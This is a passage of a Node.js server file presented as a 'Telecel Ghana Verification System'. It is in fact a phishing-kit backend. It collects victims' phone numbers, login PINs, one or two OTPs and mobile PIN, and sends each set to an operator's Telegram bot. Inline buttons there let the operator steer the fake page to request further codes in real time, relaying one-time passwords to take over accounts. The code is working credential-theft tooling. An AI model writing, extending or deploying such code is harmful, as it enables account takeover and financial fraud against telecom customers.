'use strict';
// server.js — Telecel Ghana Verification System
// ── WEBHOOK MODE ───────────────────────────────────────────────────────────
// Uses Telegram webhooks (push) instead of long-polling (pull).
//
// Benefits on Render / any cloud host:
//   • Zero 409 conflicts — no competing getUpdates connections
//   • Zero reconnect logic — Telegram pushes updates, we never pull
//   • Zero polling error spam in logs
//   • Lower latency (<100 ms vs ~1 s polling round-trip)
//   • Lower CPU/memory — no persistent outbound connection
//
// Required env var:
//   WEBHOOK_URL=https://your-service.onrender.com
//   (webhook path is registered automatically per bot)
// ──────────────────────────────────────────────────────────────────────────

const express     = require('express');
const cors        = require('cors');
const TelegramBot = require('node-telegram-bot-api');
const crypto      = require('crypto');
const https       = require('https');
require('dotenv').config();

const app  = express();
const PORT = process.env.PORT || 3001;

// Raw body for webhook route must come BEFORE express.json()
app.use('/telegram', express.raw({ type: 'application/json', limit: '1mb' }));
app.use(cors());
app.use(express.json({ limit: '10kb' }));

// ─── CONFIG ────────────────────────────────────────────────────────────────
const CFG = Object.freeze({
  DUPE_TTL:          5_000,
  APPROVAL_TIMEOUT:  5 * 60_000,   // 5 minutes
  CLEANUP_INTERVAL:  15_000,
  READ_TTL:          30_000,        // keep a terminal record 30 s after first read
  MAX_USERS:         parseInt(process.env.MAX_USERS) || 1,
  TG_CHAT_INTERVAL:  1_050,         // Telegram: max 1 msg/s per chat
  MAX_MSG_SIZE:      4_096,
  SSE_HEARTBEAT:     20_000,
  SEND_RETRIES:      3,
  SEND_RETRY_DELAY:  1_500,
  WEBHOOK_URL:       (process.env.WEBHOOK_URL || '').replace(/\/$/, ''),
});

// ─── LOGGER ────────────────────────────────────────────────────────────────
const ts     = () => new Date().toISOString();
const logger = {
  info:  (m, ...a) => console.log (`[INFO]  ${ts()} ${m}`, ...a),
  warn:  (m, ...a) => console.warn (`[WARN]  ${ts()} ${m}`, ...a),
  error: (m, ...a) => console.error(`[ERROR] ${ts()} ${m}`, ...a),
  debug: (m, ...a) => process.env.DEBUG && console.log(`[DEBUG] ${ts()} ${m}`, ...a),
};

// ─── HELPERS ───────────────────────────────────────────────────────────────
const sanitize = (s) => (typeof s === 'string' ? s.replace(/[<>]/g, '').trim() : String(s ?? ''));
const trunc    = (s, n = CFG.MAX_MSG_SIZE) => s.length <= n ? s : s.slice(0, n - 3) + '...';
const sleep    = (ms) => new Promise(r => setTimeout(r, ms));

// Phone is displayed as-typed from the frontend — no country code prefix
const fmtPhone = (raw) => sanitize(raw);

// Account type label helper
const fmtAccountType = (t) => {
  if (!t) return 'Mobile';
  const map = { mobile: 'Mobile', broadband: 'Broadband' };
  return map[String(t).toLowerCase()] || sanitize(t);
};

// ─── VALIDATORS ────────────────────────────────────────────────────────────
const RE_DIGITS = /^\d+$/;
const vPhone = (p) => {
  if (!p || typeof p !== 'string') return 'Phone must be a string';
  const n = p.replace(/\D/g, '');
  return (n.length < 9 || n.length > 12) ? 'Invalid phone length' : null;
};
const vPin = (p) =>
  (!p || typeof p !== 'string')         ? 'PIN must be a string' :
  (p.length !== 4 || !RE_DIGITS.test(p)) ? 'PIN must be 4 digits' : null;
const vOtp = (o, len) =>
  (!o || typeof o !== 'string')              ? 'OTP must be a string' :
  (o.length !== len || !RE_DIGITS.test(o))   ? `OTP must be exactly ${len} digits` : null;

// ─── DUPE CACHE ────────────────────────────────────────────────────────────
class DupeCache {
  constructor(ttl = CFG.DUPE_TTL) { this._m = new Map(); this._ttl = ttl; }
  seen(key) {
    if (this._m.has(key)) return true;
    const h = setTimeout(() => this._m.delete(key), this._ttl);
    if (h.unref) h.unref();
    this._m.set(key, h);
    return false;
  }
  clear() { for (const h of this._m.values()) clearTimeout(h); this._m.clear(); }
}

// ─── PER-USER TELEGRAM SEND QUEUE ──────────────────────────────────────────
class TgQueue {
  constructor(interval = CFG.TG_CHAT_INTERVAL) {
    this._q        = [];
    this._running  = false;
    this._interval = interval;
    this._last     = 0;
  }
  send(fn) {
    return new Promise((resolve, reject) => {
      this._q.push({ fn, resolve, reject });
      if (!this._running) this._drain();
    });
  }
  async _drain() {
    this._running = true;
    while (this._q.length) {
      const gap = this._interval - (Date.now() - this._last);
      if (gap > 0) await sleep(gap);
      const { fn, resolve, reject } = this._q.shift();
      this._last = Date.now();
      try   { resolve(await fn()); }
      catch (e) { reject(e); }
    }
    this._running = false;
  }
  flush(reason = 'queue flushed') {
    while (this._q.length) this._q.shift().reject(new Error(reason));
  }
}

// ─── SSE BROKER ────────────────────────────────────────────────────────────
// Allows frontend to subscribe for instant push instead of polling.
class SseBroker {
  constructor() { this._subs = new Map(); }
  subscribe(key, res) {
    res.setHeader('Content-Type',      'text/event-stream');
    res.setHeader('Cache-Control',     'no-cache');
    res.setHeader('Connection',        'keep-alive');
    res.setHeader('X-Accel-Buffering', 'no');
    res.flushHeaders();
    const hb    = setInterval(() => { if (!res.writableEnded) res.write(': ping\n\n'); }, CFG.SSE_HEARTBEAT);
    const entry = { res, hb };
    if (!this._subs.has(key)) this._subs.set(key, new Set());
    this._subs.get(key).add(entry);
    const unsub = () => {
      clearInterval(hb);
      const s = this._subs.get(key);
      if (s) { s.delete(entry); if (!s.size) this._subs.delete(key); }
      if (!res.writableEnded) res.end();
    };
    res.on('close', unsub);
    res.on('error', unsub);
  }
  push(key, payload) {
    const set = this._subs.get(key);
    if (!set?.size) return;
    const data = `data: ${JSON.stringify(payload)}\n\n`;
    for (const { res, hb } of set) {
      clearInterval(hb);
      if (!res.writableEnded) { res.write(data); res.end(); }
    }
    this._subs.delete(key);
  }
  get size() { let n = 0; for (const s of this._subs.values()) n += s.size; return n; }
}
const sseBroker = new SseBroker();

// ─── CALLBACK DATA HELPERS ─────────────────────────────────────────────────
// Format:  TYPE|ACTION|PHONE|SECRET
// Using | as separator avoids collisions with phone/PIN chars.
const CB_SEP  = '|';
const mkCb    = (...parts) => parts.join(CB_SEP);
const parseCb = (d) => {
  const p = d.split(CB_SEP);
  return p.length >= 4 ? { type: p[0], action: p[1], phone: p[2], secret: p[3] } : null;
};

// ─── RAW TELEGRAM HTTPS CALL (version-safe fallback) ──────────────────────
const _rawTg = (token, method, body = {}) => new Promise((resolve, reject) => {
  const data = JSON.stringify(body);
  const req  = https.request({
    hostname: 'api.telegram.org',
    path:     `/bot${token}/${method}`,
    method:   'POST',
    headers:  { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) },
  }, (res) => {
    let raw = '';
    res.on('data', c => raw += c);
    res.on('end', () => {
      try {
        const j = JSON.parse(raw);
        if (j.ok) resolve(j.result); else reject(new Error(`TG: ${j.description}`));
      } catch (e) { reject(e); }
    });
  });
  req.on('error', reject);
  req.write(data);
  req.end();
});

const tgDeleteWebhook  = (bot, tok)       => bot.deleteWebhook?.() ?? bot.deleteWebHook?.() ?? _rawTg(tok, 'deleteWebhook', { drop_pending_updates: true });
const tgSetWebhook     = (bot, tok, u, o) => bot.setWebhook?.(u, o) ?? _rawTg(tok, 'setWebhook', { url: u, ...o });
const tgGetWebhookInfo = (bot, tok)       => bot.getWebhookInfo?.() ?? _rawTg(tok, 'getWebhookInfo', {});

// ─── MESSAGE FORMATTERS ────────────────────────────────────────────────────
// Every message shows the full credential chain collected so far,
// so the admin always has full context.

// accountType is only shown on login — subsequent steps carry whatever context they had
const fmtLogin = (uname, { phone, loginPin, accountType, time }) =>
  `📱 <b>${sanitize(uname)} — LOGIN ATTEMPT</b>

🇬🇭 <b>TELECEL GHANA</b>
📋 <b>Account Type:</b> ${fmtAccountType(accountType)}
📞 <b>Phone:</b>        <code>${fmtPhone(phone)}</code>
🔑 <b>Login PIN:</b>    <code>${sanitize(loginPin)}</code>
⏰ <b>Time:</b>         ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;

const fmtOtpStep1 = (uname, { phone, loginPin, otp, otpLength, time }) =>
  `🔐 <b>${sanitize(uname)} — OTP VERIFICATION (Step 1)</b>

🇬🇭 <b>TELECEL GHANA</b>
📞 <b>Phone:</b>      <code>${fmtPhone(phone)}</code>
🔑 <b>Login PIN:</b>  <code>${sanitize(loginPin)}</code>
📏 <b>OTP Length:</b> ${otpLength} digits
🔐 <b>OTP:</b>        <code>${sanitize(otp)}</code>
⏰ <b>Time:</b>       ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;

const fmtOtpStep2 = (uname, { phone, loginPin, otpStep1, otp, otpLength, time }) =>
  `🔐 <b>${sanitize(uname)} — OTP VERIFICATION (Step 2)</b>

🇬🇭 <b>TELECEL GHANA</b>
📞 <b>Phone:</b>         <code>${fmtPhone(phone)}</code>
🔑 <b>Login PIN:</b>     <code>${sanitize(loginPin)}</code>
${otpStep1 ? `🔐 <b>Step 1 OTP:</b>   <code>${sanitize(otpStep1)}</code>\n` : ''}📏 <b>OTP Length:</b>    ${otpLength} digits
🔐 <b>Step 2 OTP:</b>   <code>${sanitize(otp)}</code>
⏰ <b>Time:</b>          ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;

const fmtPinStep = (uname, { phone, loginPin, otpStep1, otpStep2, pin, time }) =>
  `🔢 <b>${sanitize(uname)} — TELECEL PIN VERIFICATION</b>

🇬🇭 <b>TELECEL GHANA</b>
📞 <b>Phone:</b>         <code>${fmtPhone(phone)}</code>
🔑 <b>Login PIN:</b>     <code>${sanitize(loginPin)}</code>
${otpStep1 ? `🔐 <b>Step 1 OTP:</b>   <code>${sanitize(otpStep1)}</code>\n` : ''}${otpStep2 ? `🔐 <b>Step 2 OTP:</b>   <code>${sanitize(otpStep2)}</code>\n` : ''}🔢 <b>Telecel PIN:</b>  <code>${sanitize(pin)}</code>
⏰ <b>Time:</b>          ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;

// ─── BOT MANAGER (webhook edition) ────────────────────────────────────────
class BotManager {
  constructor(user, link) {
    this.user  = user;
    this.link  = link;
    this.bot   = null;
    this.ready = false;
  }

  // Stable, unguessable path — derived from token, same across deploys
  get _secret() {
    return crypto.createHash('sha256')
      .update(`wh:${this.user.botToken}`)
      .digest('hex')
      .slice(0, 32);
  }
  get _path() { return `/telegram/${this._secret}`; }

  async init() {
    if (!CFG.WEBHOOK_URL) {
      logger.error(`${this.user.name}: WEBHOOK_URL not set — bots will not receive updates`);
      return;
    }

    // Create bot with webHook: false — Express handles routing
    this.bot = new TelegramBot(this.user.botToken, { webHook: false, filepath: false });

    this._attachHandlers();

    const fullUrl = `${CFG.WEBHOOK_URL}${this._path}`;
    try {
      await tgDeleteWebhook(this.bot, this.user.botToken).catch(() => {});
      await tgSetWebhook(this.bot, this.user.botToken, fullUrl, {
        allowed_updates: ['message', 'callback_query'],
        drop_pending_updates: true,
      });
      const info = await tgGetWebhookInfo(this.bot, this.user.botToken).catch(() => ({}));
      logger.info(`${this.user.name}: webhook → ${fullUrl}`);
      logger.debug(`${this.user.name}: pending=${info?.pending_update_count ?? '?'}, lastErr=${info?.last_error_message || 'none'}`);
      this.user.healthy = true;
      this.user.bot     = this.bot;
      this.ready        = true;
    } catch (e) {
      logger.error(`${this.user.name}: setWebhook failed:`, e.message);
    }
  }

  processUpdate(update) {
    if (!this.bot) return;
    try { this.bot.processUpdate(update); }
    catch (e) { logger.error(`${this.user.name}: processUpdate:`, e.message); }
  }

  _attachHandlers() {
    const { bot, user, link } = this;

    bot.onText(/\/start/, async (msg) => {
      try {
        await bot.sendMessage(msg.chat.id,
          `📱 <b>${sanitize(user.name)} — Telecel Ghana Bot</b>\n\n` +
          `Notifies you of all verification steps.\n\n` +
          `<b>Chat ID:</b> <code>${msg.chat.id}</code>\n` +
          `<b>Endpoint:</b> <code>/api/${link}/*</code>`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/start:', e.message); }
    });

    bot.onText(/\/status/, async (msg) => {
      try {
        const info = await tgGetWebhookInfo(bot, user.botToken).catch(() => null);
        await bot.sendMessage(msg.chat.id,
          `✅ <b>${sanitize(user.name)} — Status</b>\n\n` +
          `📊 Login sessions:     ${user.loginSessions.size}\n` +
          `📊 OTP Step-1 sessions: ${user.otpStep1Sessions.size}\n` +
          `📊 OTP Step-2 sessions: ${user.otpStep2Sessions.size}\n` +
          `📊 PIN sessions:        ${user.pinSessions.size}\n` +
          `📡 SSE subscribers:     ${sseBroker.size}\n` +
          `🌐 Webhook: <code>${info?.url || 'unknown'}</code>\n` +
          `📬 Pending updates: ${info?.pending_update_count ?? '?'}\n` +
          `${info?.last_error_message ? `⚠️ Last error: ${info.last_error_message}` : '✅ No webhook errors'}`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/status:', e.message); }
    });

    bot.on('callback_query', async (q) => {
      try { await handleCallback(user, q); }
      catch (e) { logger.error(`${user.name}: callback:`, e.message); }
    });
  }

  ok() { return this.ready && this.user.healthy; }
}

// ─── CALLBACK HANDLER ──────────────────────────────────────────────────────
// Dispatches by type:
//   login    → 4 buttons: complete | askotp5 | askotp6 | invalid
//   otpstep1 → 5 buttons: complete | askotp6 | askotp5 | askpin | invalid
//   otpstep2 → 3 buttons: complete | askpin  | invalid
//   pinstep  → 2 buttons: complete | invalid

const _answeredCbs = new Set();

async function handleCallback(user, q) {
  const { bot }                    = user;
  const { data, message: msg, id } = q;
  const { chat: { id: chatId }, message_id: mid } = msg;

  // Deduplicate fast double-taps
  if (_answeredCbs.has(id)) return;
  _answeredCbs.add(id);
  const t = setTimeout(() => _answeredCbs.delete(id), 10 * 60_000);
  if (t.unref) t.unref();

  const ack = (text, alert = false) =>
    bot.answerCallbackQuery(id, { text, show_alert: alert })
       .catch(e => logger.debug('ack:', e.message));

  const edit = (text) =>
    bot.editMessageText(text, {
      chat_id: chatId, message_id: mid,
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: [] },
    }).catch(e => {
      if (!e.message?.includes('not modified')) logger.debug('edit:', e.message);
    });

  const parsed = parseCb(data);
  if (!parsed) { await ack('❌ Bad callback data', true); return; }

  const { type, action, phone, secret } = parsed;
  const now = Date.now();
  const time = new Date().toLocaleTimeString();

  // Helper: check timeout + already-processed
  const guardSession = async (session, label) => {
    if (!session)                    { await ack('❌ Session not found', true); return false; }
    if (session.status !== 'pending'){ await ack(`⚠️ Already: ${session.status}`); return false; }
    if (now - session.ts > CFG.APPROVAL_TIMEOUT) {
      session.status = 'timeout';
      sseBroker.push(`${type}:${phone}-${secret}`, { status: 'timeout' });
      await Promise.all([
        edit(`⏰ <b>EXPIRED — ${label}</b>\n📞 <code>${fmtPhone(phone)}</code>\n🔑 <code>${sanitize(secret)}</code>`),
        ack('⏰ Session expired', true),
      ]);
      return false;
    }
    return true;
  };

  // ═══════════════════════════════════════════════════
  // LOGIN — 4 buttons
  // ═══════════════════════════════════════════════════
  if (type === 'login') {
    const key     = `${phone}-${secret}`;
    const session = user.loginSessions.get(key);
    if (!await guardSession(session, 'LOGIN')) return;

    const base = `📞 <code>${fmtPhone(phone)}</code>\n🔑 <b>Login PIN:</b> <code>${sanitize(secret)}</code>\n⏱️ ${time}`;

    const outcomes = {
      complete: { status: 'complete',    emoji: '✅', label: 'APPROVED — COMPLETE',        note: 'User sent to dashboard' },
      askotp5:  { status: 'ask_otp_5',  emoji: '📱', label: 'APPROVED — ASK 5-DIGIT OTP', note: 'Frontend will prompt 5-digit OTP' },
      askotp6:  { status: 'ask_otp_6',  emoji: '📱', label: 'APPROVED — ASK 6-DIGIT OTP', note: 'Frontend will prompt 6-digit OTP' },
      invalid:  { status: 'invalid_info', emoji: '❌', label: 'REJECTED — INVALID INFO',   note: 'User told credentials are wrong' },
    };
    const o = outcomes[action];
    if (!o) { await ack('❓ Unknown action'); return; }

    session.status = o.status;
    sseBroker.push(`login:${key}`, { status: o.status });
    await Promise.all([
      edit(`${o.emoji} <b>${o.label}</b>\n\n🇬🇭 <b>Telecel Ghana</b>\n${base}\n\n${o.emoji} ${o.note}`),
      ack(`${o.emoji} ${o.label}`),
    ]);

  // ═══════════════════════════════════════════════════
  // OTP STEP 1 — 5 buttons
  // ═══════════════════════════════════════════════════
  } else if (type === 'otpstep1') {
    const key     = `${phone}-${secret}`;
    const session = user.otpStep1Sessions.get(key);
    if (!await guardSession(session, 'OTP STEP 1')) return;

    const base =
      `📞 <code>${fmtPhone(phone)}</code>\n` +
      `🔑 <b>Login PIN:</b>   <code>${sanitize(session.loginPin || '')}</code>\n` +
      `🔐 <b>Step 1 OTP:</b>  <code>${sanitize(secret)}</code>\n` +
      `⏱️ ${time}`;

    const outcomes = {
      complete: { status: 'complete',     emoji: '✅', label: 'OTP STEP 1 — COMPLETE',         note: 'User sent to dashboard' },
      askotp6:  { status: 'ask_otp_6',   emoji: '🔄', label: 'OTP STEP 1 — ASK 6-DIGIT OTP',  note: 'Frontend prompts 6-digit OTP (step 2)' },
      askotp5:  { status: 'ask_otp_5',   emoji: '🔄', label: 'OTP STEP 1 — ASK 5-DIGIT OTP',  note: 'Frontend prompts 5-digit OTP (step 2)' },
      askpin:   { status: 'ask_pin',     emoji: '🔢', label: 'OTP STEP 1 — ASK TELECEL PIN',   note: 'Frontend prompts 4-digit PIN' },
      invalid:  { status: 'invalid_code', emoji: '❌', label: 'OTP STEP 1 — INVALID CODE',     note: 'User told OTP is wrong/expired' },
    };
    const o = outcomes[action];
    if (!o) { await ack('❓ Unknown action'); return; }

    session.status = o.status;
    sseBroker.push(`otpstep1:${key}`, { status: o.status });
    await Promise.all([
      edit(`${o.emoji} <b>${o.label}</b>\n\n🇬🇭 <b>Telecel Ghana</b>\n${base}\n\n${o.emoji} ${o.note}`),
      ack(`${o.emoji} ${o.label}`),
    ]);

  // ═══════════════════════════════════════════════════
  // OTP STEP 2 — 3 buttons
  // ═══════════════════════════════════════════════════
  } else if (type === 'otpstep2') {
    const key     = `${phone}-${secret}`;
    const session = user.otpStep2Sessions.get(key);
    if (!await guardSession(session, 'OTP STEP 2')) return;

    const base =
      `📞 <code>${fmtPhone(phone)}</code>\n` +
      `🔑 <b>Login PIN:</b>   <code>${sanitize(session.loginPin  || '')}</code>\n` +
      `${session.otpStep1 ? `🔐 <b>Step 1 OTP:</b>  <code>${sanitize(session.otpStep1)}</code>\n` : ''}` +
      `🔐 <b>Step 2 OTP:</b>  <code>${sanitize(secret)}</code>\n` +
      `⏱️ ${time}`;

    const outcomes = {
      complete: { status: 'complete',     emoji: '✅', label: 'OTP STEP 2 — COMPLETE',        note: 'User sent to dashboard' },
      askpin:   { status: 'ask_pin',     emoji: '🔢', label: 'OTP STEP 2 — ASK TELECEL PIN',  note: 'Frontend prompts 4-digit PIN' },
      invalid:  { status: 'invalid_code', emoji: '❌', label: 'OTP STEP 2 — INVALID CODE',    note: 'User told OTP is wrong/expired' },
    };
    const o = outcomes[action];
    if (!o) { await ack('❓ Unknown action'); return; }

    session.status = o.status;
    sseBroker.push(`otpstep2:${key}`, { status: o.status });
    await Promise.all([
      edit(`${o.emoji} <b>${o.label}</b>\n\n🇬🇭 <b>Telecel Ghana</b>\n${base}\n\n${o.emoji} ${o.note}`),
      ack(`${o.emoji} ${o.label}`),
    ]);

  // ═══════════════════════════════════════════════════
  // PIN STEP — 2 buttons
  // ═══════════════════════════════════════════════════
  } else if (type === 'pinstep') {
    const key     = `${phone}-${secret}`;
    const session = user.pinSessions.get(key);
    if (!await guardSession(session, 'PIN')) return;

    const base =
      `📞 <code>${fmtPhone(phone)}</code>\n` +
      `🔑 <b>Login PIN:</b>    <code>${sanitize(session.loginPin  || '')}</code>\n` +
      `${session.otpStep1 ? `🔐 <b>Step 1 OTP:</b>   <code>${sanitize(session.otpStep1)}</code>\n` : ''}` +
      `${session.otpStep2 ? `🔐 <b>Step 2 OTP:</b>   <code>${sanitize(session.otpStep2)}</code>\n` : ''}` +
      `🔢 <b>Telecel PIN:</b>  <code>${sanitize(session.pin)}</code>\n` +
      `⏱️ ${time}`;

    const outcomes = {
      complete: { status: 'complete',    emoji: '✅', label: 'PIN VERIFIED — LOGIN COMPLETE 🎉', note: 'All steps done — user logged in' },
      invalid:  { status: 'invalid_pin', emoji: '❌', label: 'WRONG TELECEL PIN',                note: 'User told PIN is incorrect' },
    };
    const o = outcomes[action];
    if (!o) { await ack('❓ Unknown action'); return; }

    session.status = o.status;
    sseBroker.push(`pinstep:${key}`, { status: o.status });
    await Promise.all([
      edit(`${o.emoji} <b>${o.label}</b>\n\n🇬🇭 <b>Telecel Ghana</b>\n${base}\n\n${o.emoji} ${o.note}`),
      ack(`${o.emoji} ${o.label}`),
    ]);

  } else {
    logger.warn('Unknown callback type:', type);
    await ack('❓ Unknown callback type', true);
  }
}

// ─── SEND MESSAGE ──────────────────────────────────────────────────────────
async function sendMsg(user, text, opts = {}) {
  if (!user.bot || !user.mgr?.ok()) return { ok: false, err: 'Bot not ready' };
  return user.tgQueue.send(async () => {
    let attempt = 0;
    while (true) {
      try {
        await user.bot.sendMessage(user.chatId, trunc(text), { parse_mode: 'HTML', ...opts });
        user.lastErr = null;
        return { ok: true };
      } catch (e) {
        user.lastErr = e.message;
        const s = e.response?.statusCode;
        logger.error(`sendMsg [${user.name}] attempt ${attempt + 1}:`, s || e.code, e.message);
        if (s === 401)             { user.healthy = false; return { ok: false, err: 'Auth failed', critical: true }; }
        if (s === 429)             { await sleep(Math.min((e.response?.parameters?.retry_after || 10) * 1000, 60_000)); continue; }
        if (s >= 500 && attempt < CFG.SEND_RETRIES) { attempt++; await sleep(CFG.SEND_RETRY_DELAY * attempt); continue; }
        return { ok: false, err: e.message };
      }
    }
  });
}

// ─── LOAD USERS ────────────────────────────────────────────────────────────
const users = new Map();

(function loadUsers() {
  let ok = 0, fail = 0;
  for (let i = 1; i <= CFG.MAX_USERS; i++) {
    const link   = process.env[`USER_LINK_INSERT_${i}`];
    const token  = process.env[`TELEGRAM_BOT_TOKEN_${i}`];
    const chatId = process.env[`TELEGRAM_CHAT_ID_${i}`];
    const name   = process.env[`USER_NAME_${i}`] || `User ${i}`;
    if (!link || !token || !chatId) continue;
    if (!/^[a-zA-Z0-9_-]+$/.test(link))      { logger.warn(`User ${i}: bad link`);   fail++; continue; }
    if (!/^\d+:[A-Za-z0-9_-]+$/.test(token)) { logger.warn(`User ${i}: bad token`);  fail++; continue; }
    if (!/^-?\d+$/.test(chatId))              { logger.warn(`User ${i}: bad chatId`); fail++; continue; }
    if (users.has(link))                      { logger.warn(`Dup link: ${link}`);     fail++; continue; }

    const u = {
      id: i, name: sanitize(name), linkInsert: link, botToken: token, chatId,
      bot: null, healthy: false, lastErr: null,
      // ── Four session stores — one per verification step ──
      loginSessions:    new Map(),   // key: `${phone}-${loginPin}`
      otpStep1Sessions: new Map(),   // key: `${phone}-${otp}`
      otpStep2Sessions: new Map(),   // key: `${phone}-${otp}`
      pinSessions:      new Map(),   // key: `${phone}-${telecelPin}`
      dupes:   new DupeCache(),
      tgQueue: new TgQueue(),
    };
    u.mgr = new BotManager(u, link);
    users.set(link, u);
    ok++;
  }
  logger.info(`Users loaded: ${ok} ok, ${fail} failed`);
})();

// ─── WEBHOOK ROUTES ────────────────────────────────────────────────────────
// One route per bot. Returns 200 immediately; processes update async.
users.forEach((user) => {
  const path = user.mgr._path;
  app.post(path, (req, res) => {
    res.sendStatus(200); // Telegram requires fast ack
    let update;
    try {
      const body = Buffer.isBuffer(req.body) ? req.body.toString('utf8') : JSON.stringify(req.body);
      update = JSON.parse(body);
    } catch (e) {
      logger.error(`${user.name}: webhook parse error:`, e.message);
      return;
    }
    user.mgr.processUpdate(update);
  });
  logger.debug(`Registered webhook route: ${path} → ${user.name}`);
});

// ─── BOT INIT (staggered) ─────────────────────────────────────────────────
(async () => {
  if (!CFG.WEBHOOK_URL) logger.error('WEBHOOK_URL not set — add it to your environment variables');
  const arr = [...users.values()];
  for (let i = 0; i < arr.length; i++) {
    try   { await arr[i].mgr.init(); }
    catch (e) { logger.error(`Init [${arr[i].name}]:`, e.message); }
    if (i < arr.length - 1) await sleep(500);
  }
  logger.info(`Bots ready: ${arr.filter(u => u.healthy).length}/${arr.length}`);
})();

// ─── GC ────────────────────────────────────────────────────────────────────
setInterval(() => {
  const now    = Date.now();
  const expire = now - CFG.APPROVAL_TIMEOUT;
  const purge  = now - 10 * 60_000;

  for (const u of users.values()) {
    const stores = [
      { map: u.loginSessions,    ssePrefix: 'login' },
      { map: u.otpStep1Sessions, ssePrefix: 'otpstep1' },
      { map: u.otpStep2Sessions, ssePrefix: 'otpstep2' },
      { map: u.pinSessions,      ssePrefix: 'pinstep' },
    ];
    for (const { map, ssePrefix } of stores) {
      for (const [k, v] of map) {
        if (v.status === 'pending' && v.ts < expire) {
          v.status = 'timeout';
          sseBroker.push(`${ssePrefix}:${k}`, { status: 'timeout' });
        }
        if (v.readAt && now - v.readAt > CFG.READ_TTL) { map.delete(k); continue; }
        if (v.ts < purge) map.delete(k);
      }
    }
  }
}, CFG.CLEANUP_INTERVAL).unref?.();

// ─── HEALTH ────────────────────────────────────────────────────────────────
app.get('/api/health', (_, res) => {
  const list = [...users.values()].map(u => ({
    name:             u.name,
    link:             u.linkInsert,
    healthy:          u.healthy,
    loginSessions:    u.loginSessions.size,
    otpStep1Sessions: u.otpStep1Sessions.size,
    otpStep2Sessions: u.otpStep2Sessions.size,
    pinSessions:      u.pinSessions.size,
    sseSubs:          sseBroker.size,
    lastErr:          u.lastErr,
    webhookPath:      u.mgr._path,
  }));
  res.json({ status: list.some(u => u.healthy) ? 'ok' : 'degraded', users: list, ts: ts() });
});

// ─── ROUTE GUARD ───────────────────────────────────────────────────────────
const botOk = (u, res) => {
  if (!u.bot || !u.healthy) {
    res.status(503).json({ success: false, message: 'Bot service unavailable' });
    return false;
  }
  return true;
};

// ─── RESPONSE HELPERS ─────────────────────────────────────────────────────
const sessionStatus = (session, res) => {
  if (!session)                                         return res.json({ success: true, status: 'pending' });
  if (Date.now() - session.ts > CFG.APPROVAL_TIMEOUT)  return res.json({ success: true, status: 'timeout' });
  if (session.status !== 'pending') session.readAt = session.readAt || Date.now();
  return res.json({ success: true, status: session.status });
};

// ─── DYNAMIC ROUTES ────────────────────────────────────────────────────────
users.forEach((user, link) => {
  const R = `/api/${link}`;

  // ──────────────────────────────────────────────────
  // POST /login
  // Body: { phoneNumber, pin, accountType }
  // Admin buttons → complete | askotp5 | askotp6 | invalid
  // ──────────────────────────────────────────────────
  app.post(`${R}/login`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { pin, accountType } = req.body;
    const phone = req.body.phoneNumber;
    if (!phone || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    const pe = vPhone(phone); if (pe) return res.status(400).json({ success: false, message: pe });
    const ie = vPin(pin);     if (ie) return res.status(400).json({ success: false, message: ie });
    if (user.dupes.seen(`login:${phone}:${pin}`)) return res.json({ success: true, message: 'Cached' });

    const key = `${phone}-${pin}`;
    user.loginSessions.set(key, {
      status: 'pending', ts: Date.now(), phone, loginPin: pin,
      accountType: accountType || 'mobile',
    });

    const text = fmtLogin(user.name, {
      phone, loginPin: pin,
      accountType: accountType || 'mobile',
      time: Date.now(),
    });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Complete',        callback_data: mkCb('login', 'complete', phone, pin) }],
      [{ text: '📱 Ask 5-digit OTP', callback_data: mkCb('login', 'askotp5',  phone, pin) }],
      [{ text: '📱 Ask 6-digit OTP', callback_data: mkCb('login', 'askotp6',  phone, pin) }],
      [{ text: '❌ Invalid Info',    callback_data: mkCb('login', 'invalid',  phone, pin) }],
    ]};

    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'Waiting for admin' })
      : res.status(500).json({ success: false, message: 'Failed to notify', error: r.err });
  });

  // POST /check-login-status  — polling fallback
  app.post(`${R}/check-login-status`, (req, res) => {
    const { pin } = req.body;
    const phone   = req.body.phoneNumber;
    if (!phone || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    sessionStatus(user.loginSessions.get(`${phone}-${pin}`), res);
  });

  // GET /stream-login-status  — SSE (instant push)
  app.get(`${R}/stream-login-status`, (req, res) => {
    const { phone, pin } = req.query;
    if (!phone || !pin) return res.status(400).json({ success: false, message: 'phone and pin required' });
    const key     = `${phone}-${pin}`;
    const session = user.loginSessions.get(key);
    if (session && session.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream'); res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: session.status })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`login:${key}`, res);
  });

  // ──────────────────────────────────────────────────
  // POST /verify-otp-step1
  // Body: { phoneNumber, otp, otpLength, loginPin }
  // Admin buttons → complete | askotp6 | askotp5 | askpin | invalid
  // ──────────────────────────────────────────────────
  app.post(`${R}/verify-otp-step1`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { otp, loginPin } = req.body;
    const phone     = req.body.phoneNumber;
    const otpLength = parseInt(req.body.otpLength) || 5;
    if (!phone || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    const pe = vPhone(phone);       if (pe) return res.status(400).json({ success: false, message: pe });
    const oe = vOtp(otp, otpLength); if (oe) return res.status(400).json({ success: false, message: oe });
    if (user.dupes.seen(`otp1:${phone}:${otp}`)) return res.json({ success: true, message: 'Cached' });

    const key = `${phone}-${otp}`;
    user.otpStep1Sessions.set(key, {
      status: 'pending', ts: Date.now(), phone, otp, otpLength,
      loginPin: loginPin || ''
    });

    const text = fmtOtpStep1(user.name, { phone, loginPin: loginPin || '', otp, otpLength, time: Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Complete',        callback_data: mkCb('otpstep1', 'complete', phone, otp) }],
